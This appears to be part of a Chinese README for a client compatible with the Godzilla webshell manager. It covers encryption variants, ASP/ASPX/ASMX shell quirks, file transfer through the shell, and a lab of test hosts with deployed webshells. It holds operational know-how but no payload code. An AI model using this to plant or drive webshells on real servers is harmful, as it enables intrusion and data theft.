| `asp_eval.asp` | ✅ 27 字节入口马，内层 shell 以 hex 塞进 evalRequest |

ASP 的特殊点：标记只取 md5 的前 6 位与第 20~26 位（短标记，便于在 HTML 噪声里定位）；
XOR 用 `key[i % len(key)]`，16 字节 key 时等价于 PHP 的 `(i+1)&0xF`。

C# 的两个坑：① RAW 变体不能声明 `Content-Type: urlencoded`，否则 ASP.NET 抢先把 body 读走；
② ASMX 是 SOAP，WebMethod 名 = pass，pass 必须是合法 C# 标识符。

交叉验证：`JAVA_AES_BASE64` / `CSHAP_AES_BASE64` 的密文与 `tools/javaref/AesRef.java`（JDK 21，
`AES`=ECB/PKCS5 与 `AES/CBC/PKCS5Padding`）输出逐字节相同 → 与哥斯拉 Java 端算法完全一致。

## 已知限制

- **PHP 8.1+ 会有 `trim(): Passing null` 弃用告警**：这是马本体（`payload.php` 的 `evalFunc`）在
  新版 PHP 上的问题，不是客户端问题；正常 PHP 7.x 目标不会出现。若告警混进输出，属正常现象。
- 文件传输：≤1MB 走单包（`readFileContent`/`uploadFile`），>1MB 自动走分片（`bigFileDownload`/
  `bigFileUpload`，默认 1MB/片，`-chunk` 可调，`-big` 强制）。**ASP 目标要注意**：IIS 经典 ASP
  的 `AspMaxRequestEntityAllowed` 默认约 200KB，1MB 片会被 413 拒绝，需 `-chunk 128` 之类的小分片。
- `-get/-put` 的 `本地:远端` 用**最后一个冒号**切分，Windows 盘符 `C:\x` 会正确保留。
- Git Bash 会把 `/tmp` 这类参数自动转成 `C:/Users/.../Temp`，命令行测试请加 `MSYS_NO_PATHCONV=1`。
- **ASMX 的 pass 必须是合法 C# 标识符**（会变成 WebMethod 名），含 `!`、`@` 等特殊字符的口令会编译失败。
- **ASP 的 pass 会进 Cookie 名**（`Cookie: <pass>=user`），含特殊字符可能被 IIS 拒；建议用字母数字。
- C# 马用 `System.Text.Encoding.Default` 编解码，英文系统上是 cp1252；取中文输出需 `-e GBK` 且目标为中文系统。

## 联调环境记录（示例）

- `192.0.2.10:8888/shell.php|raw.php|eval.php`（示例凭据 `pass` / `CHANGE_ME_KEY`）；
  停掉：`pkill -f "php -S 0.0.0.0:8888"`。
- `192.0.2.10:8090/test_shell.jsp|raw_shell.jsp`（Tomcat 9.0.125，同上凭据）；
  停掉：`/opt/apache-tomcat-9.0.125/bin/shutdown.sh`。
- `192.0.2.11`（Win7）：已用 `dism` 启用 IIS + ASP.NET + 经典 ASP，站点根 `C://inetpub//wwwroot`，
  部署了 `c_shell.aspx` / `c_shell.ashx` / `c_raw.aspx` / `c_ws.asmx` / `c_eval.aspx` 与
  `asp_base64.asp` / `asp_xor.asp` / `asp_raw.asp` / `asp_xor_raw.asp` / `asp_eval.asp`。
